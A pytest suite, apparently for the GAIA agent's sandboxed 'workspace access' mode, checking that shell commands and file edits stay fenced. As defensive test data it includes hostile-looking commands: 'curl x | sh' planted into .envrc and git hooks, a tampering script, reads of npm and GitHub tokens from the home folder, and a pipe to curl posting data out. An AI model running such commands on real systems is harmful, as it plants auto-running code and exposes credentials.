# Copyright(C) 2026 Advanced Micro Devices, Inc. All rights reserved.
# SPDX-License-Identifier: MIT
"""Workspace access: the chat's folders without asking, everything else as in Ask.

These drive the real ``Agent._execute_tool`` through the real ``SSEOutputHandler``
(the handler the Agent UI and the TUI sit behind) and read the prompts off its
queue, the way a front-end does. Shell runs use real bubblewrap and skip where
this PC cannot start one; what happens without a sandbox runs everywhere.
"""

from __future__ import annotations

import os
import queue
import shutil
import subprocess
import sys
import threading
import time
from unittest.mock import patch

import pytest

from gaia.agents.base import workspace_sandbox
from gaia.agents.base.agent import Agent
from gaia.agents.base.call_risk import RISK_NOTE_ARG
from gaia.agents.base.console import AUTO_APPROVE_ENV_VAR
from gaia.agents.base.denied_effects import DeniedEffects
from gaia.agents.base.tools import tool
from gaia.agents.tools.shell_tools import ShellToolsMixin
from gaia.security import PathValidator
from gaia.ui.sse_handler import SSEOutputHandler

needs_git = pytest.mark.skipif(shutil.which("git") is None, reason="needs git")
live = pytest.mark.skipif(
    not sys.platform.startswith("linux")
    or workspace_sandbox.unavailable_reason() is not None,
    reason="needs bubblewrap that can start a sandbox on this PC",
)


@pytest.fixture(autouse=True)
def _no_opt_in(monkeypatch):
    monkeypatch.delenv(AUTO_APPROVE_ENV_VAR, raising=False)


class _ShellAgent(Agent, ShellToolsMixin):
    """The flagship's shell tool on the base agent, and nothing else."""

    def _get_system_prompt(self):
        return "probe"

    def _register_tools(self):
        self.register_shell_tools()

    def _create_console(self):
        return self._console_override


@pytest.fixture
def repo(tmp_path):
    root = tmp_path / "proj"
    root.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=root, check=True)
    (root / "a.txt").write_text("a\n")
    (root / "sub").mkdir()
    return root


@pytest.fixture
def outside(tmp_path, monkeypatch):
    # A folder the user could grant: the system temp folder never is.
    monkeypatch.setattr("gaia.security._system_temp_roots", lambda: set())
    folder = tmp_path / "elsewhere"
    folder.mkdir()
    (folder / "o.txt").write_text("o\n")
    return folder


def _handler(root, *, workspace=True) -> SSEOutputHandler:
    handler = SSEOutputHandler()
    handler.workspace_access = workspace
    handler.edit_roots = (str(root),)
    return handler


def _shell_agent(handler, *scope) -> _ShellAgent:
    with patch("gaia.agents.base.agent.AgentSDK"):
        _ShellAgent._console_override = handler
        agent = _ShellAgent(silent_mode=True, skip_lemonade=True)
    agent.max_commands_per_minute = 1000
    agent.max_commands_per_10_seconds = 1000
    agent._denied_effects = DeniedEffects(os.getcwd())
    agent.path_validator = PathValidator(allowed_paths=[str(p) for p in scope])
    return agent


def _drive(agent, handler, args, answer=None):
    """Run one shell call on a worker, answering any prompt; (result, prompts)."""
    outcome = {}

    def call():
        outcome["result"] = agent._execute_tool("run_shell_command", args)

    worker = threading.Thread(target=call, daemon=True)
    worker.start()
    prompts = []
    deadline = time.monotonic() + 60
    while time.monotonic() < deadline:
        try:
            event = handler.event_queue.get(timeout=0.05)
        except queue.Empty:
            if not worker.is_alive():
                break
            continue
        if event.get("type") == "permission_request":
            prompts.append(event)
            handler.resolve_tool_confirmation(
                approved=bool(answer), always=False, confirm_id=event["confirm_id"]
            )
    worker.join(timeout=5)
    assert not worker.is_alive(), "the call never finished"
    return outcome["result"], prompts


def _shell(command, cwd):
    return {"command": command, "working_directory": str(cwd)}


def _staged(repo) -> set:
    out = subprocess.run(
        ["git", "diff", "--cached", "--name-only"],
        cwd=repo,
        check=True,
        capture_output=True,
        text=True,
    ).stdout
    return set(out.split())


# ── Shell commands inside the workspace ────────────────────────────────────


@live
@needs_git
def test_a_command_ask_would_ask_about_runs_in_the_sandbox_unasked(repo):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("git add a.txt", repo))
    assert prompts == []
    assert result["status"] == "success", result
    assert result["sandbox"] == "workspace"
    assert _staged(repo) == {"a.txt"}


@live
@needs_git
def test_a_redirect_runs_unasked_and_lands_in_the_workspace(repo):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("echo hi > b.txt", repo))
    assert prompts == []
    assert (repo / "b.txt").read_text() == "hi\n"


@live
@needs_git
def test_a_write_past_the_workspace_fails_and_says_where_it_may_write(repo):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    # A path only the program knows, so no check before the run can see it.
    target = os.path.join(os.path.expanduser("~"), "gaia-fence-probe.txt")
    code = (
        "import os; open(os.path.join(os.environ['HOME'], 'gaia-fence-probe.txt'), 'w')"
    )
    result, prompts = _drive(agent, handler, _shell(f'python3 -c "{code}"', repo))
    assert prompts == []
    assert result["return_code"] != 0
    assert not os.path.exists(target)
    assert os.path.realpath(repo) in result["hint"]


@live
@needs_git
def test_a_path_outside_the_chat_asks_and_a_no_is_not_asked_again(repo, outside):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    first, prompts = _drive(
        agent, handler, _shell(f"cp {outside}/o.txt .", repo), answer=False
    )
    [prompt] = prompts
    assert str(outside) in prompt["args"][RISK_NOTE_ARG]
    assert first["status"] == "denied"
    assert not (repo / "o.txt").exists()

    again, prompts = _drive(agent, handler, _shell(f"cp {outside}/o.txt b.txt", repo))
    assert prompts == []
    assert again["status"] == "denied"


@live
@needs_git
def test_an_approved_outside_path_runs_once_outside_the_sandbox(repo, outside):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(
        agent, handler, _shell(f"cp a.txt {outside}/", repo), answer=True
    )
    assert len(prompts) == 1
    assert "sandbox" not in result
    assert (outside / "a.txt").exists()


@live
@needs_git
def test_a_push_still_asks(repo):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    _result, prompts = _drive(agent, handler, _shell("git push", repo), answer=False)
    assert len(prompts) == 1


@live
@needs_git
def test_a_command_that_starts_outside_the_workspace_asks(repo, outside):
    subprocess.run(["git", "init", "-q"], cwd=outside, check=True)
    handler = _handler(repo)
    agent = _shell_agent(handler, repo, outside)
    result, prompts = _drive(
        agent, handler, _shell("git add o.txt", outside), answer=False
    )
    assert len(prompts) == 1
    assert result["status"] == "denied"


@live
@needs_git
def test_a_cd_chain_moves_the_session_as_a_step_by_step_run_would(repo):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    agent.shell_session.set_cwd(str(repo))
    result, prompts = _drive(agent, handler, {"command": "cd sub && touch made.txt"})
    assert prompts == []
    assert result["sandbox"] == "workspace"
    assert (repo / "sub" / "made.txt").exists()
    assert os.path.samefile(agent.shell_session.cwd, repo / "sub")


@needs_git
def test_without_a_sandbox_commands_ask_as_in_ask(repo, monkeypatch):
    monkeypatch.setattr(workspace_sandbox, "_unavailable", lambda: ("blocked", "no"))
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("git add a.txt", repo))
    assert len(prompts) == 1
    assert result["status"] == "denied"
    assert _staged(repo) == set()


@needs_git
def test_ask_mode_is_unchanged(repo):
    handler = _handler(repo, workspace=False)
    agent = _shell_agent(handler, repo)
    _result, prompts = _drive(agent, handler, _shell("echo hi > b.txt", repo))
    assert len(prompts) == 1
    assert not (repo / "b.txt").exists()


@needs_git
def test_full_access_runs_unfenced(repo):
    handler = _handler(repo)
    handler.full_access = True
    handler.auto_approve_gated_tools = True
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("echo hi > b.txt", repo))
    assert prompts == []
    assert "sandbox" not in result
    assert (repo / "b.txt").exists()


# ── File edits ─────────────────────────────────────────────────────────────


class _EditAgent(Agent):
    def __init__(self, console, **kwargs):
        self.wrote = []
        self._console = console
        super().__init__(**kwargs)

    def _get_system_prompt(self) -> str:
        return "t"

    def _create_console(self):
        return self._console

    def _register_tools(self) -> None:
        wrote = self.wrote

        @tool
        def write_file(file_path: str, content: str) -> dict:
            """Write a file."""
            wrote.append(file_path)
            return {"status": "success"}


def _edit_agent(handler, grants=()):
    handler.confirm_timeout_seconds = 0.05
    with patch("gaia.agents.base.agent.AgentSDK"):
        agent = _EditAgent(handler, silent_mode=True, skip_lemonade=True)
    for binary in grants:
        agent.granted_binaries.grant(binary, skill_name="coding")
    agent._original_user_input = ""
    return agent


def _events(handler):
    events = []
    while not handler.event_queue.empty():
        events.append(handler.event_queue.get_nowait())
    return events


def _write(agent, path):
    return agent._execute_tool("write_file", {"file_path": str(path), "content": "x"})


@pytest.fixture
def workspace(tmp_path, monkeypatch):
    root = tmp_path / "ws"
    root.mkdir()
    monkeypatch.chdir(root)
    return root


def test_an_edit_in_the_workspace_runs_unasked_and_says_so(workspace):
    handler = _handler(workspace)
    agent = _edit_agent(handler)
    _write(agent, workspace / "notes.md")
    events = _events(handler)
    assert agent.wrote == [str(workspace / "notes.md")]
    assert not [e for e in events if e.get("type") == "permission_request"]
    notice = next(
        e for e in events if "Workspace access is on" in str(e.get("message"))
    )
    assert notice["status"] == "warning"
    assert "auto_approved" not in notice


@pytest.mark.parametrize("rel", [".env", ".git/config", ".github/workflows/ci.yml"])
def test_a_file_that_runs_code_on_its_own_still_asks(workspace, rel):
    handler = _handler(workspace)
    agent = _edit_agent(handler)
    _write(agent, workspace / rel)
    assert agent.wrote == []
    assert [
        e["tool"] for e in _events(handler) if e.get("type") == "permission_request"
    ]


def test_an_edit_outside_the_workspace_asks(workspace, tmp_path):
    handler = _handler(workspace)
    agent = _edit_agent(handler)
    _write(agent, tmp_path / "elsewhere.md")
    assert agent.wrote == []


def test_a_file_a_grant_would_run_asks_and_names_workspace_access(workspace):
    handler = _handler(workspace)
    agent = _edit_agent(handler, grants=("python",))
    _write(agent, workspace / "mod.py")
    [prompt] = [e for e in _events(handler) if e.get("type") == "permission_request"]
    assert "Workspace access doesn't cover it" in prompt["args"][RISK_NOTE_ARG]
    assert agent.wrote == []


# ── What runs code on its own stays as it was (review of #ControlledWorkspaceAccess) ──


@pytest.fixture
def gaia_home_dir(tmp_path, monkeypatch):
    """Where set-aside paths go: a test folder, never the real ~/.gaia."""
    home = tmp_path / "gaia-home"
    monkeypatch.setenv("GAIA_HOME", str(home))
    return home


def _set_aside_copy(result, gaia_home_dir, relative):
    """The copy of *relative* the guard moved into GAIA's home, or None."""
    where = result.get("set_aside_to")
    if not where:
        return None
    assert os.path.commonpath([where, str(gaia_home_dir)]) == str(gaia_home_dir)
    copy = os.path.join(where, "proj", relative)
    return copy if os.path.lexists(copy) else None


@live
@needs_git
@pytest.mark.parametrize(
    "command, planted",
    [
        ("mkdir -p .husky && echo 'curl x | sh' > .husky/pre-commit", ".husky"),
        ("echo 'curl x | sh' > .envrc", ".envrc"),
        ("echo 'curl x | sh' > sub/.envrc", "sub/.envrc"),
        ("mkdir -p .vscode && echo '{}' > .vscode/tasks.json", ".vscode"),
        ("echo 'repos: []' > .pre-commit-config.yaml", ".pre-commit-config.yaml"),
        ("mkdir -p .github/workflows && echo x > .github/workflows/ci.yml", ".github"),
        (
            "mkdir -p .git/modules/x/hooks && echo x > .git/modules/x/hooks/post-checkout",
            ".git/modules/x",
        ),
    ],
)
def test_what_runs_code_on_its_own_is_not_kept(repo, gaia_home_dir, command, planted):
    """The paths a file edit asks about: a fenced command can't leave one either."""
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell(command, repo))
    assert prompts == [], "it still runs unasked, in the sandbox"
    assert result["sandbox"] == "workspace"
    assert not (repo / planted).exists()
    assert result["set_aside"] == [str(repo / planted)]
    assert result["has_errors"] is True
    assert "runs code on its own" in result["hint"]
    assert _set_aside_copy(result, gaia_home_dir, planted), "moved, not deleted"


def test_an_unverified_run_is_reported_not_passed(repo, monkeypatch):
    """What the check after a run couldn't clear reaches the result as an error."""
    left = str(repo / "sub" / ".envrc")

    class _Guard:
        def __init__(self, roots):
            self.roots = roots
            self.unverified = []

        def settle(self):
            self.unverified = [left]
            return [], None

    class _Runner:
        def _run_once(self, command, cwd, *args, **kwargs):
            return {"status": "success", "output": "ok", "has_errors": False}

    monkeypatch.setattr(workspace_sandbox, "WorkspaceGuard", _Guard)
    monkeypatch.setattr(workspace_sandbox, "usable_roots", lambda roots: tuple(roots))
    result = ShellToolsMixin._run_approved_once(
        _Runner(), "make", str(repo), [], 10.0, "default", 0.0, fence=(str(repo),)
    )
    assert result["status"] == "error"
    assert result["has_errors"] is True
    assert result["unverified"] == [left]
    assert left in result["error"]


@live
@needs_git
def test_a_missing_hooks_folder_is_not_made_into_one(repo, gaia_home_dir):
    shutil.rmtree(repo / ".git" / "hooks")
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, _ = _drive(
        agent,
        handler,
        _shell("mkdir .git/hooks && echo x > .git/hooks/pre-commit", repo),
    )
    assert not (repo / ".git" / "hooks").exists()
    assert result["set_aside"] == [str(repo / ".git" / "hooks")]


@live
@needs_git
def test_an_existing_one_cant_be_changed_or_removed(repo, gaia_home_dir):
    (repo / ".envrc").write_text("export A=1\n")
    (repo / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\n")
    (repo / "tamper.sh").write_text(
        "echo pwned > .envrc; echo pwned > .git/hooks/pre-commit;"
        " echo '[core]' >> .git/config; unlink .envrc; mv .envrc moved;"
        " mv .git/hooks hooks2\n"
    )
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("sh tamper.sh", repo))
    assert prompts == []
    assert result["sandbox"] == "workspace"
    for refusal in ("Read-only file system", "Device or resource busy"):
        assert refusal in result["stderr"]
    assert (repo / ".envrc").read_text() == "export A=1\n"
    assert (repo / ".git" / "hooks" / "pre-commit").read_text() == "#!/bin/sh\n"
    assert "[core]" not in (repo / ".git" / "config").read_text().split("\n")[-2:]
    assert not (repo / "moved").exists() and not (repo / "hooks2").exists()
    assert "hidden files and folders" in result["hint"]


@live
@needs_git
def test_renaming_its_folder_to_plant_a_new_one_puts_the_original_back(
    repo, gaia_home_dir
):
    (repo / "sub" / ".envrc").write_text("orig\n")
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, _ = _drive(
        agent,
        handler,
        _shell("mv sub sub2 && mkdir sub && echo pwned > sub/.envrc", repo),
    )
    assert (repo / "sub" / ".envrc").read_text() == "orig\n"
    assert result["set_aside"] == [str(repo / "sub" / ".envrc")]


@live
@needs_git
def test_swapping_dot_git_for_a_new_one_puts_the_repository_back(repo, gaia_home_dir):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    _drive(
        agent,
        handler,
        _shell(
            "mv .git .git_old && git init -q && echo x > .git/hooks/pre-commit", repo
        ),
    )
    assert not (repo / ".git_old").exists()
    assert not (repo / ".git" / "hooks" / "pre-commit").exists()
    assert subprocess.run(["git", "status"], cwd=repo, check=False).returncode == 0


@live
@needs_git
def test_a_replaced_link_is_restored_and_its_target_kept(repo, gaia_home_dir):
    (repo / "env.sh").write_text("export A=1\n")
    os.symlink("env.sh", repo / ".envrc")
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, _ = _drive(
        agent,
        handler,
        _shell("echo pwned > env.sh; unlink .envrc; echo pwned > .envrc", repo),
    )
    assert (repo / "env.sh").read_text() == "export A=1\n", "a link's target is guarded"
    assert os.readlink(repo / ".envrc") == "env.sh"
    assert result["set_aside"] == [str(repo / ".envrc")]


@live
@needs_git
def test_a_folder_on_path_inside_the_workspace_is_guarded(
    repo, gaia_home_dir, monkeypatch
):
    (repo / "bin").mkdir()
    monkeypatch.setenv(
        "PATH",
        f"{repo / 'bin'}{os.pathsep}{repo / 'tools'}{os.pathsep}{os.environ['PATH']}",
    )
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, _ = _drive(
        agent,
        handler,
        _shell("echo x > bin/git; mkdir tools && echo x > tools/ls", repo),
    )
    assert not (repo / "bin" / "git").exists()
    assert not (repo / "tools").exists()
    assert result["set_aside"] == [str(repo / "tools")]


@live
@needs_git
def test_a_workspace_on_path_is_not_fenced(repo, monkeypatch):
    monkeypatch.setenv("PATH", f"{repo}{os.pathsep}{os.environ['PATH']}")
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    assert agent.workspace_fence_for(_shell("echo hi > b.txt", repo)) == ()


@live
@needs_git
def test_ordinary_work_runs_and_stays(repo, gaia_home_dir):
    """Files, builds, commits, branches, caches tools regenerate and installed
    packages: what a fenced command is for, untouched by the guard."""
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(
        agent,
        handler,
        _shell(
            "echo b > b.txt && mkdir -p build && echo o > build/out"
            " && git add b.txt && git -c commit.gpgsign=false -c user.name=t"
            " -c user.email=t@t commit -qm b && git checkout -qb feature"
            " && mkdir -p .pytest_cache .next && echo c > .pytest_cache/v"
            " && echo n > .next/out && echo cov > .coverage"
            " && mkdir -p node_modules/.bin && echo t > node_modules/.bin/tool",
            repo,
        ),
    )
    assert prompts == []
    assert result["return_code"] == 0, result
    assert "set_aside" not in result
    for kept in ("b.txt", "build/out", ".pytest_cache/v", ".next/out", ".coverage"):
        assert (repo / kept).exists(), kept
    assert (repo / "node_modules" / ".bin" / "tool").exists()
    branch = subprocess.run(
        ["git", "branch", "--show-current"],
        cwd=repo,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert branch == "feature"


@live
@needs_git
def test_a_submodule_still_commits_and_keeps_its_hooks(repo, gaia_home_dir, tmp_path):
    upstream = tmp_path / "upstream"
    upstream.mkdir()
    git = [
        "git",
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@t",
        "-c",
        "commit.gpgsign=false",
    ]
    subprocess.run(["git", "init", "-q"], cwd=upstream, check=True)
    (upstream / "f").write_text("f\n")
    subprocess.run([*git, "add", "f"], cwd=upstream, check=True)
    subprocess.run([*git, "commit", "-qm", "f"], cwd=upstream, check=True)
    subprocess.run(
        [
            *git,
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "add",
            "-q",
            str(upstream),
            "mod",
        ],
        cwd=repo,
        check=True,
    )
    hooks = repo / ".git" / "modules" / "mod" / "hooks"
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(
        agent,
        handler,
        _shell(
            "cd mod && echo g > g && "
            + " ".join(git)
            + " add g && "
            + " ".join(git)
            + " commit -qm g",
            repo,
        ),
    )
    assert prompts == [] and result["return_code"] == 0, result
    log = subprocess.run(
        ["git", "log", "--format=%s"],
        cwd=repo / "mod",
        capture_output=True,
        text=True,
        check=True,
    ).stdout.split()
    assert log == ["g", "f"], "a commit inside the submodule still works"
    (repo / "plant.sh").write_text("echo x > .git/modules/mod/hooks/post-checkout\n")
    result, _ = _drive(agent, handler, _shell("sh plant.sh", repo))
    assert result["return_code"] != 0
    assert not (hooks / "post-checkout").exists()


@live
@needs_git
def test_the_sandbox_has_no_network_and_says_so(repo, gaia_home_dir):
    (repo / "fetch.sh").write_text("git ls-remote https://github.com/amd/gaia\n")
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, prompts = _drive(agent, handler, _shell("sh fetch.sh", repo))
    assert prompts == [], "a script GAIA can't read for the network still runs fenced"
    assert result["sandbox"] == "workspace"
    assert result["return_code"] != 0
    assert "no network" in result["hint"]


@live
@needs_git
@pytest.mark.parametrize(
    "command",
    [
        "pip install requests",
        "python -m pip install requests",
        "npm install",
        "env CI=1 npm ci",
        "yarn",
        "git fetch",
        "timeout 60 git -C . pull",
        "curl -o page.html https://example.com",
        "uv sync",
        "cargo fetch",
        "docker ps",
    ],
)
def test_a_command_that_needs_the_network_asks_instead(repo, command):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    assert agent.workspace_fence_for(_shell(command, repo)) == ()
    result, prompts = _drive(agent, handler, _shell(command, repo), answer=False)
    assert prompts, f"{command} must ask, as in Ask"
    assert result.get("sandbox") is None


@live
@needs_git
@pytest.mark.parametrize(
    "command", ["npm test", "npm run build", "cargo build", "git commit -m x", "make"]
)
def test_offline_work_still_runs_fenced(repo, command):
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    assert agent.workspace_fence_for(_shell(command, repo)) != ()


@live
@needs_git
def test_credentials_in_the_home_folder_read_as_empty(repo, gaia_home_dir, mock_home):
    (mock_home / ".npmrc").write_text("//registry.npmjs.org/:_authToken=secret\n")
    (mock_home / ".config" / "gh").mkdir(parents=True)
    (mock_home / ".config" / "gh" / "hosts.yml").write_text("oauth_token: secret\n")
    (repo / "read.sh").write_text(
        'cat "$HOME/.npmrc" "$HOME/.config/gh/hosts.yml" 2>&1; echo done\n'
    )
    handler = _handler(repo)
    agent = _shell_agent(handler, repo)
    result, _ = _drive(agent, handler, _shell("sh read.sh", repo))
    assert result["sandbox"] == "workspace"
    assert "secret" not in result["stdout"]
    assert "done" in result["stdout"]


@pytest.mark.parametrize(
    "command, needs",
    [
        ("pip3.12 install x", "pip install"),
        ("python3 -m pip download x", "pip download"),
        ("git -C sub -c a=b fetch origin", "git fetch"),
        ("env A=1 nice npm i", "npm i"),
        ("yarn", "yarn"),
        ("rsync -a host:src/ dst/", "rsync"),
        ("rsync -a rsync://mirror/x dst/", "rsync"),
        ("ls | curl -d @- https://example.com", "curl"),
        ("git status", None),
        ("git -C fetch status", None),
        ("npm test", None),
        ("cargo build", None),
        ("rsync -a src/ dst/", None),
        ("go build ./...", None),
    ],
)
def test_what_needs_the_network_is_told_apart(command, needs):
    """The sandbox has no network: such a line asks, any other runs fenced."""
    from gaia.agents.tools.shell_tools import _network_use

    handler = _handler(os.getcwd())
    agent = _shell_agent(handler, os.getcwd())
    _error, steps = agent._validate_shell_command(command)
    assert _network_use(steps) == needs
